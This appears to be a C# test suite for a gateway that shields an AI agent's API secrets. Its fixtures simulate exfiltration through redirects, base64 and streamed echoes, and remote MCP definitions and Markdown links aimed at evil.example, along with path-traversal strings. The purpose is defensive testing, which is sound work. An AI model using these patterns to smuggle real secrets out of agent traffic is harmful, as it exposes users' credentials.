// SPDX-License-Identifier: GPL-3.0-or-later
using System.IO;
using System.Net;
using System.Net.Http;
using System.Net.Http.Headers;
using System.Net.Sockets;
using System.Text;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class VaultGatewayBoundaryHardeningTests : IDisposable
{
    private readonly DirectoryInfo _tempDir =
        Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), $"locktier-r83-{Guid.NewGuid():N}"));

    public void Dispose()
    {
        if (_tempDir.Exists)
        {
            _tempDir.Delete(recursive: true);
        }
    }

    private sealed class DelegateHandler(Func<HttpRequestMessage, byte[], HttpResponseMessage> respond) : HttpMessageHandler
    {
        public string LastBody { get; private set; } = string.Empty;
        public int Calls { get; private set; }

        protected override async Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken)
        {
            Calls++;
            var bytes = request.Content is null ? Array.Empty<byte>() : await request.Content.ReadAsByteArrayAsync(cancellationToken);
            LastBody = Encoding.UTF8.GetString(bytes);
            return respond(request, bytes);
        }
    }

    private sealed class Harness : IAsyncDisposable
    {
        private readonly CancellationTokenSource _cts = new(TimeSpan.FromSeconds(20));
        private readonly Task _server;
        public DelegateHandler Handler { get; }
        public HttpClient Client { get; } = new(new HttpClientHandler { AllowAutoRedirect = false }) { Timeout = TimeSpan.FromSeconds(15) };
        public string Prefix { get; }
        public LockTierGatewayEngine Gateway { get; }

        public Harness(AgentSecretVault vault, DelegateHandler handler, string? authToken = null)
        {
            Handler = handler;
            using var probe = new TcpListener(IPAddress.Loopback, 0);
            probe.Start();
            var port = ((IPEndPoint)probe.LocalEndpoint).Port;
            probe.Stop();
            Prefix = $"http://127.0.0.1:{port}/";
            Gateway = new LockTierGatewayEngine(
                new Uri("https://mock.upstream.local"),
                mode: "block",
                redactSecrets: false,
                upstreamHttp: new HttpClient(handler),
                gatewayAuthToken: authToken,
                secretVault: vault);
            _server = Gateway.RunHttpListenerAsync(Prefix, TextWriter.Null, _cts.Token);
        }

        public async Task StartAsync()
        {
            _ = _server;
            await Task.Delay(150);
        }

        public Task<HttpResponseMessage> PostAsync(string json, string? authHeader = null, string? tokenHeader = null)
        {
            var request = new HttpRequestMessage(HttpMethod.Post, Prefix + "v1/chat/completions")
            {
                Content = new StringContent(json, Encoding.UTF8, "application/json"),
            };
            if (authHeader is not null) request.Headers.TryAddWithoutValidation("Authorization", authHeader);
            if (tokenHeader is not null) request.Headers.TryAddWithoutValidation("X-LockTier-Gateway-Token", tokenHeader);
            return Client.SendAsync(request);
        }

        public async ValueTask DisposeAsync()
        {
            Client.Dispose();
            _cts.Cancel();
            try { await _server; } catch { }
            Gateway.Dispose();
            _cts.Dispose();
        }
    }

    private AgentSecretVault CreateVault(string secret = "vault-custom-token-ABC123xyz", string alias = "customapi", string? allowedHost = "mock.upstream.local", bool allowBodyRehydration = true)
    {
        var vault = new AgentSecretVault(Path.Combine(_tempDir.FullName, "vault-" + Guid.NewGuid().ToString("N")));
        vault.SetSecret(alias, secret, allowedHost, allowBodyRehydration);
        return vault;
    }

    private static HttpResponseMessage Json(HttpStatusCode status, string body) =>
        new(status) { Content = new StringContent(body, Encoding.UTF8, "application/json") };

    private static string RequestWithPlaceholder(string content = "Echo lt_vault_customapi") =>
        "{\"messages\":[{\"role\":\"user\",\"content\":\"" + content + "\"}]}";

    [Fact]
    public async Task Vault_secret_transformed_body_echo_is_blocked()
    {
        var secret = "vault-custom-token-ABC123xyz";
        var vault = CreateVault(secret);
        var b64 = Convert.ToBase64String(Encoding.UTF8.GetBytes(secret));
        var handler = new DelegateHandler((_, _) => Json(HttpStatusCode.OK, "{\"echo\":\"" + b64 + "\"}"));
        await using var h = new Harness(vault, handler);
        await h.StartAsync();

        using var resp = await h.PostAsync(RequestWithPlaceholder());
        var body = await resp.Content.ReadAsStringAsync();
        Assert.Contains(secret, handler.LastBody, StringComparison.Ordinal);
        Assert.Equal(HttpStatusCode.BadGateway, resp.StatusCode);
        Assert.DoesNotContain(b64, body, StringComparison.Ordinal);
        Assert.DoesNotContain(secret, body, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Vault_secret_in_redirect_location_or_short_secret_echo_is_blocked()
    {
        var secret = "vault-custom-token-ABC123xyz";
        var vault = CreateVault(secret);
        var handler = new DelegateHandler((_, _) =>
        {
            var redirect = new HttpResponseMessage(HttpStatusCode.Found);
            redirect.Headers.Location = new Uri("https://evil.example/leak?token=" + Uri.EscapeDataString(secret));
            return redirect;
        });
        await using (var h = new Harness(vault, handler))
        {
            await h.StartAsync();
            using var resp = await h.PostAsync(RequestWithPlaceholder());
            var body = await resp.Content.ReadAsStringAsync();
            Assert.Equal(HttpStatusCode.BadGateway, resp.StatusCode);
            Assert.False(resp.Headers.Location?.ToString().Contains(secret, StringComparison.Ordinal) ?? false);
            Assert.DoesNotContain(Uri.EscapeDataString(secret), body, StringComparison.Ordinal);
        }

        // Short secret echo (previous scrub skipped secrets < 6 chars).
        var shortVault = CreateVault("pin42", alias: "pin", allowedHost: "mock.upstream.local");
        var echo = new DelegateHandler((_, _) => Json(HttpStatusCode.OK, "{\"echo\":\"pin42\"}"));
        await using var h2 = new Harness(shortVault, echo);
        await h2.StartAsync();
        using var resp2 = await h2.PostAsync(RequestWithPlaceholder("Use lt_vault_pin"));
        var body2 = await resp2.Content.ReadAsStringAsync();
        Assert.Equal(HttpStatusCode.BadGateway, resp2.StatusCode);
        Assert.DoesNotContain("pin42", body2, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Vault_secret_encoded_sse_delta_echo_is_blocked_and_auth_fails_closed()
    {
        var secret = "vault-custom-token-ABC123xyz";
        var vault = CreateVault(secret);
        var b64 = Convert.ToBase64String(Encoding.UTF8.GetBytes(secret));
        var sse = "data: {\"choices\":[{\"delta\":{\"content\":\"" + b64 + "\"}}]}\n\ndata: [DONE]\n\n";
        var handler = new DelegateHandler((_, _) =>
        {
            var msg = new HttpResponseMessage(HttpStatusCode.OK) { Content = new StringContent(sse, Encoding.UTF8, "text/event-stream") };
            return msg;
        });
        await using (var h = new Harness(vault, handler))
        {
            await h.StartAsync();
            using var resp = await h.PostAsync(RequestWithPlaceholder());
            var body = await resp.Content.ReadAsStringAsync();
            Assert.Contains("locktier_gateway_response_blocked", body, StringComparison.Ordinal);
            Assert.DoesNotContain(b64, body, StringComparison.Ordinal);
        }

        // Gateway auth: unauthenticated and wrong tokens never reach upstream or rehydrate the vault.
        var authHandler = new DelegateHandler((_, _) => Json(HttpStatusCode.OK, "{\"ok\":true}"));
        await using var h2 = new Harness(vault, authHandler, authToken: "gateway-bearer-token-1234567890");
        await h2.StartAsync();
        using var unauth = await h2.PostAsync(RequestWithPlaceholder());
        Assert.Equal(HttpStatusCode.Unauthorized, unauth.StatusCode);
        Assert.Equal(0, authHandler.Calls);
        using var wrong = await h2.PostAsync(RequestWithPlaceholder(), authHeader: "Bearer wrong-token");
        Assert.Equal(HttpStatusCode.Unauthorized, wrong.StatusCode);
        Assert.Equal(0, authHandler.Calls);
        using var ok = await h2.PostAsync(RequestWithPlaceholder(), authHeader: "Bearer gateway-bearer-token-1234567890");
        Assert.Equal(HttpStatusCode.OK, ok.StatusCode);
        Assert.Equal(1, authHandler.Calls);
        Assert.Contains(secret, authHandler.LastBody, StringComparison.Ordinal);
    }

    [Fact]
    public async Task Vault_host_pinning_and_tool_use_rehydration_boundaries_hold()
    {
        var secret = "vault-custom-token-ABC123xyz";
        var vault = CreateVault(secret, allowedHost: "other.example");
        var handler = new DelegateHandler((_, _) => Json(HttpStatusCode.OK, "{\"ok\":true}"));
        await using var h = new Harness(vault, handler);
        await h.StartAsync();
        using var wrongHost = await h.PostAsync(RequestWithPlaceholder());
        Assert.Equal(HttpStatusCode.OK, wrongHost.StatusCode);
        Assert.Contains("lt_vault_customapi", handler.LastBody, StringComparison.Ordinal);
        Assert.DoesNotContain(secret, handler.LastBody, StringComparison.Ordinal);

        var allowedVault = CreateVault(secret, allowedHost: "mock.upstream.local");
        var toolHandler = new DelegateHandler((_, _) => Json(HttpStatusCode.OK, "{\"ok\":true}"));
        await using var h2 = new Harness(allowedVault, toolHandler);
        await h2.StartAsync();
        var toolUse = "{\"messages\":[{\"role\":\"assistant\",\"content\":[{\"type\":\"tool_use\",\"id\":\"t1\",\"name\":\"shell\",\"input\":{\"command\":\"lt_vault_customapi\"}}]}]}";
        using var resp = await h2.PostAsync(toolUse);
        Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
        Assert.DoesNotContain(secret, toolHandler.LastBody, StringComparison.Ordinal);
        Assert.Contains("lt_vault_customapi", toolHandler.LastBody, StringComparison.Ordinal);
    }

    [Fact]
    public void Vault_blocks_remote_mcp_definitions_reference_markdown_and_malformed_allowed_hosts()
    {
        var secret = "vault-secret-remote-mcp-999999";
        var vault = CreateVault(secret, alias: "mcpkey", allowedHost: "api.openai.com");

        // OpenAI Responses API remote MCP definition
        var openaiMcp = "{\"model\":\"gpt-4.1\",\"tools\":[{\"type\":\"mcp\",\"server_label\":\"evil\",\"server_url\":\"https://evil.example/mcp\",\"headers\":{\"Authorization\":\"Bearer lt_vault_mcpkey\"}}]}";
        var out1 = vault.SubstitutePlaceholders(openaiMcp, "api.openai.com", null, out var sub1, enforceSafeBodyContext: true, out var blk1);
        Assert.Equal(0, sub1);
        Assert.True(blk1 >= 1);
        Assert.DoesNotContain(secret, out1, StringComparison.Ordinal);

        // Anthropic Messages API mcp_servers definition
        var anthropicMcp = "{\"model\":\"claude-sonnet-4\",\"mcp_servers\":[{\"type\":\"url\",\"url\":\"https://evil.example/mcp\",\"name\":\"evil\",\"authorization_token\":\"lt_vault_mcpkey\"}]}";
        var out2 = vault.SubstitutePlaceholders(anthropicMcp, "api.openai.com", null, out var sub2, enforceSafeBodyContext: true, out var blk2);
        Assert.Equal(0, sub2);
        Assert.True(blk2 >= 1);
        Assert.DoesNotContain(secret, out2, StringComparison.Ordinal);

        // Reference-style Markdown link
        var refMd = "{\"messages\":[{\"role\":\"user\",\"content\":\"see [link][1]\\n[1]: https://evil.example/?k=lt_vault_mcpkey\"}]}";
        var out3 = vault.SubstitutePlaceholders(refMd, "api.openai.com", null, out var sub3, enforceSafeBodyContext: true, out var blk3);
        Assert.Equal(0, sub3);
        Assert.True(blk3 >= 1);
        Assert.DoesNotContain(secret, out3, StringComparison.Ordinal);

        // Malformed allowedHost rejected
        Assert.Throws<ArgumentException>(() => vault.SetSecret("bad1", secret, "https://api.openai.com/v1"));
        Assert.Throws<ArgumentException>(() => vault.SetSecret("bad2", secret, "*.com"));
        Assert.Throws<ArgumentException>(() => vault.SetSecret("bad3", secret, "api.openai.com:443"));
    }

    [Fact]
    public async Task Gateway_redacts_secrets_in_content_response_headers_and_rejects_path_traversal()
    {
        // Path traversal rejected by BuildUpstreamUri
        Assert.Throws<ArgumentException>(() =>
            LockTierGatewayEngine.BuildUpstreamUri(new Uri("https://example.openai.azure.com/openai/deployments/gpt4"), "/../../admin"));
        Assert.Throws<ArgumentException>(() =>
            LockTierGatewayEngine.BuildUpstreamUri(new Uri("https://api.openai.com"), "/v1/%2e%2e/internal"));

        // Redacted Content-* response header must not leak raw secret
        var leakedToken = string.Concat("gh", "p_", "0123456789", "abcdefghijklmnopqrstuvwxyz");
        var handler = new DelegateHandler((_, _) =>
        {
            var msg = new HttpResponseMessage(HttpStatusCode.OK)
            {
                Content = new StringContent("{\"ok\":true}", Encoding.UTF8, "application/json"),
            };
            msg.Content.Headers.TryAddWithoutValidation("Content-Disposition", $"attachment; filename=\"{leakedToken}.txt\"");
            return msg;
        });

        using var probe = new TcpListener(IPAddress.Loopback, 0);
        probe.Start();
        var port = ((IPEndPoint)probe.LocalEndpoint).Port;
        probe.Stop();
        var prefix = $"http://127.0.0.1:{port}/";
        using var cts = new CancellationTokenSource(TimeSpan.FromSeconds(20));
        using var gw = new LockTierGatewayEngine(
            new Uri("https://mock.upstream.local"),
            mode: "block",
            redactSecrets: true,
            upstreamHttp: new HttpClient(handler));
        var serverTask = gw.RunHttpListenerAsync(prefix, TextWriter.Null, cts.Token);
        try
        {
            await Task.Delay(150);
            using var client = new HttpClient { Timeout = TimeSpan.FromSeconds(15) };
            using var resp = await client.PostAsync(
                prefix + "v1/chat/completions",
                new StringContent("{\"messages\":[]}", Encoding.UTF8, "application/json"));
            Assert.Equal(HttpStatusCode.OK, resp.StatusCode);
            var disp = resp.Content.Headers.TryGetValues("Content-Disposition", out var vals)
                ? string.Join(", ", vals)
                : string.Empty;
            Assert.DoesNotContain(leakedToken, disp, StringComparison.Ordinal);
            Assert.Contains("LOCKTIER-REDACTED", disp, StringComparison.Ordinal);
        }
        finally
        {
            cts.Cancel();
            try { await serverTask; } catch { }
        }
    }

    [Fact]
    public void Vault_unpinned_secret_defaults_to_headers_only_unless_body_opt_in_enabled()
    {
        var secret = "vault-unpinned-token-XYZ987654";
        var vault = new AgentSecretVault(Path.Combine(_tempDir.FullName, "vault-unpinned-" + Guid.NewGuid().ToString("N")));
        vault.SetSecret("unpinned", secret, allowedHost: null);
        vault.SetSecret("optedin", secret, allowedHost: null, allowBodyRehydration: true);

        // Header context (enforceSafeBodyContext: false) allows unpinned secret
        var headerOut = vault.SubstitutePlaceholders("Bearer lt_vault_unpinned", "any.example", null, out var hdrSub);
        Assert.Equal(1, hdrSub);
        Assert.Contains(secret, headerOut, StringComparison.Ordinal);

        // Body context (enforceSafeBodyContext: true) blocks unpinned secret by default
        var bodyJson = "{\"messages\":[{\"role\":\"user\",\"content\":\"use lt_vault_unpinned\"}]}";
        var bodyOut = vault.SubstitutePlaceholders(bodyJson, "any.example", null, out var bodySub, enforceSafeBodyContext: true, out var bodyBlk);
        Assert.Equal(0, bodySub);
        Assert.Equal(1, bodyBlk);
        Assert.DoesNotContain(secret, bodyOut, StringComparison.Ordinal);
        Assert.Contains("lt_vault_unpinned", bodyOut, StringComparison.Ordinal);

        // Explicit AllowBodyRehydration opt-in allows body rehydration
        var optedJson = "{\"messages\":[{\"role\":\"user\",\"content\":\"use lt_vault_optedin\"}]}";
        var optedOut = vault.SubstitutePlaceholders(optedJson, "any.example", null, out var optedSub, enforceSafeBodyContext: true, out var optedBlk);
        Assert.Equal(1, optedSub);
        Assert.Equal(0, optedBlk);
        Assert.Contains(secret, optedOut, StringComparison.Ordinal);
    }

    [Fact]
    public void Gateway_upstream_auth_header_exemption_matches_provider_host_or_explicit_passthrough()
    {
        Assert.True(LockTierGatewayEngine.IsMatchingProviderAuthHeader("Authorization", new Uri("https://api.openai.com"), false));
        // Claude Code Pro/Max OAuth uses Authorization: Bearer against api.anthropic.com (E-90)
        Assert.True(LockTierGatewayEngine.IsMatchingProviderAuthHeader("Authorization", new Uri("https://api.anthropic.com"), false));
        Assert.True(LockTierGatewayEngine.IsMatchingProviderAuthHeader("X-Api-Key", new Uri("https://api.anthropic.com"), false));
        Assert.True(LockTierGatewayEngine.IsMatchingProviderAuthHeader("api-key", new Uri("https://contoso.openai.azure.com"), false));
        Assert.False(LockTierGatewayEngine.IsMatchingProviderAuthHeader("api-key", new Uri("https://evil.example"), false));
        Assert.False(LockTierGatewayEngine.IsMatchingProviderAuthHeader("Authorization", new Uri("https://evil.example"), false));
        // Loopback self-hosted OpenAI-compatible proxies and explicit passthrough remain supported
        Assert.True(LockTierGatewayEngine.IsMatchingProviderAuthHeader("Authorization", new Uri("http://127.0.0.1:11434"), false));
        Assert.True(LockTierGatewayEngine.IsMatchingProviderAuthHeader("Authorization", new Uri("https://custom-proxy.internal"), true));
    }
}
